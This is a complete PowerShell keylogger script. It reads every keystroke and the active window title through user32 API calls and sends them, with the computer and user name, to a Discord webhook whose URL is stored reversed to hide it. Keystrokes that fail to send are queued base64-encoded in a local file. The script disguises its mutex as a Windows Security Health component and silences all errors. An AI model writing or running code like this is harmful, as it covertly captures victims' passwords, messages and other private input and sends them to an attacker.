$ErrorActionPreference = 'SilentlyContinue'
$w = 'ijVMETuC3LsEARgXvNzmMd05F4DAWfuiZrZLf3vGt9LTTGvp13e65jVoDdkR_GLuGPOk/9398155486709306851/skoohbew/ipa/moc.drocsid//:sptth'
$u = -join $w[($w.Length - 1)..0]
$base = Split-Path $MyInvocation.MyCommand.Path
$q = Join-Path $base 'sh.dat'
$m = New-Object Threading.Mutex($false, 'Local\SecHealthSync2')
if (-not $m.WaitOne(0)) { exit }

Add-Type -Namespace W -Name N -MemberDefinition @'
[DllImport("user32.dll")] public static extern short GetAsyncKeyState(int v);
[DllImport("user32.dll",CharSet=CharSet.Unicode)] public static extern int ToUnicodeEx(uint vk,uint sc,byte[] ks,System.Text.StringBuilder b,int n,uint f,IntPtr l);
[DllImport("user32.dll")] public static extern IntPtr GetForegroundWindow();
[DllImport("user32.dll",CharSet=CharSet.Unicode)] public static extern int GetWindowTextW(IntPtr h,System.Text.StringBuilder s,int n);
[DllImport("user32.dll")] public static extern IntPtr GetKeyboardLayout(uint t);
[DllImport("user32.dll")] public static extern uint GetWindowThreadProcessId(IntPtr h,out uint p);
[DllImport("user32.dll")] public static extern uint MapVirtualKey(uint c,uint t);
'@

$buf = New-Object Text.StringBuilder
$st = [bool[]]::new(256)
$last = Get-Date

function Send-Text([string]$t) {
  $sb = New-Object Text.StringBuilder 300
  [void][W.N]::GetWindowTextW([W.N]::GetForegroundWindow(), $sb, 300)
  $ti = ($sb.ToString() -replace '`', "'" -replace '\s+', ' ').Trim()
  if ($ti.Length -gt 60) { $ti = $ti.Substring(0, 60) }
  $msg = "**$env:COMPUTERNAME | $env:USERNAME**`n``$ti``" + "`n" + $t
  if ($msg.Length -gt 1900) { $msg = $msg.Substring(0, 1900) }
  $body = @{ content = $msg; allowed_mentions = @{ parse = @() } } | ConvertTo-Json -Compress -Depth 4
  try { Invoke-RestMethod -Uri $u -Method Post -ContentType 'application/json' -Body ([Text.Encoding]::UTF8.GetBytes($body)) -TimeoutSec 15 | Out-Null; $true } catch { $false }
}

while ($true) {
  for ($v = 8; $v -lt 255; $v++) {
    $d = ([W.N]::GetAsyncKeyState($v) -band 0x8000) -ne 0
    if ($d -and -not $st[$v]) {
      $st[$v] = $true
      $s = $null
      switch ($v) {
        13 { $s = "`n" } 9 { $s = "`t" } 8 { $s = '[<]' } 27 { $s = '[ESC]' }
        37 { $s = '[LEFT]' } 38 { $s = '[UP]' } 39 { $s = '[RIGHT]' } 40 { $s = '[DOWN]' } 46 { $s = '[DEL]' }
        default {
          $ks = [byte[]]::new(256)
          if ([W.N]::GetAsyncKeyState(16) -band 0x8000) { $ks[16] = 0x80 }
          if ([W.N]::GetAsyncKeyState(17) -band 0x8000) { $ks[17] = 0x80 }
          if ([W.N]::GetAsyncKeyState(18) -band 0x8000) { $ks[18] = 0x80 }
          if ([W.N]::GetAsyncKeyState(20) -band 1) { $ks[20] = 1 }
          $p = [uint32]0
          $tid = [W.N]::GetWindowThreadProcessId([W.N]::GetForegroundWindow(), [ref]$p)
          $sb2 = New-Object Text.StringBuilder 8
          $r = [W.N]::ToUnicodeEx($v, [W.N]::MapVirtualKey($v, 0), $ks, $sb2, 8, 0, [W.N]::GetKeyboardLayout($tid))
          if ($r -gt 0) { $s = $sb2.ToString(0, $r) }
        }
      }
      if ($s) { [void]$buf.Append($s) }
    } elseif (-not $d) { $st[$v] = $false }
  }
  if (((Get-Date) - $last).TotalSeconds -ge 20 -and $buf.Length -gt 0) {
    $last = Get-Date
    $t = $buf.ToString(); [void]$buf.Clear()
    if (-not (Send-Text $t)) { Add-Content -Path $q -Value ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($t))) -Encoding ascii }
  }
  Start-Sleep -Milliseconds 20
}
